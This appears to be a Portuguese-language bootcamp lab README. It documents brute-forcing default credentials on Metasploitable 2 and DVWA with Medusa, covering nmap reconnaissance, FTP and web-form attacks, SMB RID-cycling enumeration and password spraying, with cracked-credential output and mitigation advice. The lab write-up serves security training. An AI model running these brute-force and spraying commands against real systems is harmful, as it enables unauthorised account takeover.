# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

> Projeto prático do Bootcamp **Santander — Cibersegurança do Zero à Prática** (DIO).
> Simulação de ataques de força bruta em ambiente controlado, usando **Kali Linux**, **Medusa**, **Metasploitable 2** e **DVWA**, com foco em entender a técnica e propor mitigações.

⚠️ **Aviso:** todo o laboratório foi executado em **ambiente isolado** (rede host-only, sem acesso à internet/rede do host), apenas contra máquinas vulneráveis criadas para esse fim. Técnicas de força bruta só devem ser aplicadas em sistemas que você possui ou tem autorização explícita para testar.

---

## 1. Visão geral do ambiente

| Máquina | Papel | IP (host-only) |
|---|---|---|
| Kali Linux | Atacante | 192.168.56.102 |
| Metasploitable 2 | Alvo (FTP, DVWA/Apache, SMB) | 192.168.56.101 |

**Configuração no VirtualBox:**

1. Criar uma rede **Host-Only** em *Arquivo → Preferências → Rede → Redes Exclusivas de Hospedeiro → Criar* (gerou `VirtualBox Host-Only Ethernet Adapter`, faixa `192.168.56.1/24`, com DHCP habilitado).
2. Na VM **Kali**: Adaptador 1 em **NAT** (mantém acesso à internet) e Adaptador 2 em **Host-Only**, apontando para essa rede.
3. Na VM **Metasploitable 2**: Adaptador 1 em **Host-Only**, apontando para a mesma rede (fica isolada, sem acesso à internet).
4. Subir as VMs e confirmar os IPs (via DHCP da rede host-only):
   ```bash
   ip a            # no Kali (interface eth1)
   ifconfig        # no Metasploitable 2, login padrão: msfadmin / msfadmin (interface eth0)
   ```
5. Testar conectividade:
   ```bash
   ping -c 3 192.168.56.101
   ```
   Resultado: 3 pacotes enviados, 0% de perda — conectividade confirmada.

## 2. Reconhecimento inicial (Nmap)

```bash
nmap -sV -p 21,22,80,139,445 192.168.56.101
```

Serviços encontrados:

| Porta | Serviço | Versão |
|---|---|---|
| 21/tcp | FTP | vsftpd 2.3.4 |
| 22/tcp | SSH | OpenSSH 4.7p1 Debian 8ubuntu1 |
| 80/tcp | HTTP | Apache httpd 2.2.8 (Ubuntu) — hospeda o DVWA |
| 139/445/tcp | SMB | Samba smbd 3.X–4.X (workgroup: WORKGROUP) |

## 3. Wordlists utilizadas

Arquivos simples, incluídos neste repositório em `/wordlists`:

- `wordlists/usuarios.txt` — nomes de usuário comuns e específicos do Metasploitable 2
- `wordlists/senhas.txt` — senhas fracas/comuns usadas em testes de força bruta
- `wordlists/smb_usuarios.txt` — usuários reais extraídos via enumeração SMB (RID cycling), usados no ataque de password spraying

> Em um cenário real, listas maiores como `rockyou.txt` (já incluída no Kali em `/usr/share/wordlists/`) seriam usadas, mas aqui optei por listas pequenas para manter a demonstração rápida e objetiva.

## 4. Ataque de força bruta em FTP

Serviço: `vsftpd 2.3.4` na porta 21.

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp > resultado_ftp.txt
grep -i success resultado_ftp.txt
```

Parâmetros:
- `-h` → host alvo
- `-U` / `-P` → wordlists de usuário e senha
- `-M ftp` → módulo do Medusa para o protocolo FTP

**Resultado:**
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: ftp Password: 123456 [SUCCESS]
```

**Validação do acesso:**
```bash
ftp 192.168.56.101
# Name: msfadmin / Password: msfadmin
# 230 Login successful.
ftp> ls
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
ftp> quit
```

## 5. Automação de tentativas em formulário web (DVWA)

O DVWA roda em `http://192.168.56.101/dvwa/`, na seção **Brute Force**.

1. Login manual uma vez (`admin` / `password`, padrão do DVWA).
2. Em **DVWA Security**, nível ajustado para **low**.
3. A página de Brute Force envia os dados via **GET** (`?username=...&password=...&Login=Login`) e exige um cookie de sessão válido (`PHPSESSID`) + cookie `security=low` — capturados via Ferramentas de Desenvolvedor do navegador (F12 → Storage → Cookies).
4. Módulo do Medusa usado: `web-form` (específico para formulários web, diferente do módulo `http` genérico de autenticação básica). Parâmetros do módulo consultados com `medusa -M web-form -q`.

```bash
medusa -h 192.168.56.101 -u admin -P wordlists/senhas.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<valor_capturado>; security=low" \
  > resultado_dvwa.txt
grep -i success resultado_dvwa.txt
```

Parâmetros:
- `FORM` → caminho da página alvo
- `FORM-DATA` → método (`get`) e campos do formulário, na ordem usuário/senha; `Login=Login` é um campo fixo (botão de submit)
- `DENY-SIGNAL` → texto exibido quando a tentativa falha, usado pelo Medusa para diferenciar sucesso de falha
- `CUSTOM-HEADER` → envia o cookie de sessão autenticado, necessário porque a página exige login prévio

**Resultado:**
```
ACCOUNT FOUND: [web-form] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
```

> Limitação observada: como o DVWA depende de sessão (cookie), o ataque só funciona enquanto o `PHPSESSID` capturado continuar válido — se a sessão expirar, é preciso logar de novo no navegador e capturar um cookie novo.

## 6. Enumeração e password spraying em SMB

**Enumeração de usuários (RID cycling):**
```bash
enum4linux -U 192.168.56.101 > resultado_enum_smb.txt
```

Encontrou 35 contas locais via enumeração de RID, incluindo `msfadmin`, `root`, `backup`, `ftp`, `postgres`, entre outras. Lista extraída para wordlist dedicada:

```bash
awk -F'[][]' '/^user:/{print $2}' resultado_enum_smb.txt > wordlists/smb_usuarios.txt
```

**Password spraying** (lista de senhas comuns testada contra todos os usuários encontrados, com `-t 1` para reduzir risco de lockout de conta):

```bash
medusa -h 192.168.56.101 -U wordlists/smb_usuarios.txt -P wordlists/senhas.txt -M smbnt -t 1 > resultado_smb.txt
grep -i success resultado_smb.txt
```

**Resultado:**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

**Validação do acesso:**
```bash
smbclient -L //192.168.56.101 -U msfadmin%msfadmin
```
Listou os compartilhamentos disponíveis (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`), confirmando acesso administrativo via SMB.

## 7. Resultados

| Serviço | Usuário | Senha | Status |
|---|---|---|---|
| FTP | msfadmin | msfadmin | ✅ Acesso obtido |
| FTP | ftp | 123456 | ✅ Acesso obtido |
| DVWA (brute force) | admin | password | ✅ Acesso obtido |
| SMB | msfadmin | msfadmin | ✅ Acesso de Admin obtido |

*(Capturas de tela das execuções e validações estão em `/images`.)*

## 8. Recomendações de mitigação

- **Política de senhas fortes** e bloqueio de contas após N tentativas (lockout) nos serviços FTP e SMB.
- **Desativar login anônimo/usuários padrão** (ex.: `msfadmin`) e remover contas de teste em produção.
- **CAPTCHA, rate limiting e MFA** em formulários de login web, para dificultar automação de tentativas.
- **Monitoramento e alertas** (fail2ban, SIEM) para detectar múltiplas tentativas de autenticação falhas em curto intervalo.
- **Segmentação de rede** e desativação de serviços desnecessários (ex.: SMBv1, FTP sem TLS) quando não forem estritamente necessários.
- **Restringir enumeração anônima de usuários** via RID cycling (desabilitar sessões nulas no Samba), já que ela facilitou muito o password spraying neste laboratório.
- Em ambientes reais, preferir autenticação baseada em certificado/chave (SSH, VPN) em vez de usuário/senha para serviços administrativos.

## 9. Ferramentas e referências

- [Kali Linux](https://www.kali.org/)
- [Medusa — Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA](http://www.dvwa.co.uk/)
- [Nmap — Manual oficial](https://nmap.org/book/)

---

## Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── smb_usuarios.txt
└── images/
    └── (capturas de tela das execuções)
```
